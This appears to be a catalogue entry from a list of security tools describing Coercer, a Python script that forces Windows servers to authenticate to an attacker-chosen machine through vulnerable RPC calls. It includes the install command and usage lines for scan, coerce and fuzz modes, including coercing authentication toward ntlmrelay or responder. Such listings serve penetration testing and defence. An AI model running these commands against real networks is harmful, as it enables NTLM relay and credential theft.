---
name: "Coercer"
url: "https://github.com/p0dalirius/Coercer"
tagline: "Coerce a Windows server to authenticate"
order: 11
added: 2023-02-04
---

A python script to automatically coerce a Windows server to authenticate on an arbitrary machine through many methods.

Features:

- Lists open SMB pipes on the remote machine (in modes scan authenticated and fuzz authenticated)
-  Tries to connect on a list of known SMB pipes on the remote machine (in modes scan unauthenticated and fuzz unauthenticated)
-  Calls one by one all the vulnerable RPC functions to coerce the server to authenticate on an arbitrary machine.
-  Random UNC paths generation to avoid caching failed attempts (all modes)
-  Configurable delay between attempts with --delay

More feature information [here](https://github.com/p0dalirius/Coercer#features).

**Install: (pip)** 

```bash
sudo python3 -m pip install coercer
```

**Usage:** 

```bash
# Scan mode (Assess the Remote Procedure Calls listening on a machine)
./Coercer.py scan -t 192.168.1.1 -u 'username' -p 'password' -d test.locl -v

# Coerce mode (Exploit the Remote Procedure Calls on a remote machine to coerce an authentication to ntlmrelay or responder)
./Coercer.py coerce -l 192.168.1.2 -t 192.168.1.1 -u 'username' -p 'password' -d test.locl -v

# Fuzz mode (Fuzz Remote Procedure Calls listening on a machine)
./Coercer.py fuzz -t 192.168.1.1 -u 'username' -p 'password' -d test.locl -v
```

![image](https://user-images.githubusercontent.com/100603074/216737001-3195a6c4-3d41-431d-88ce-ed35ed474d33.png)

*Image used from https://github.com/p0dalirius/Coercer#quick-start*
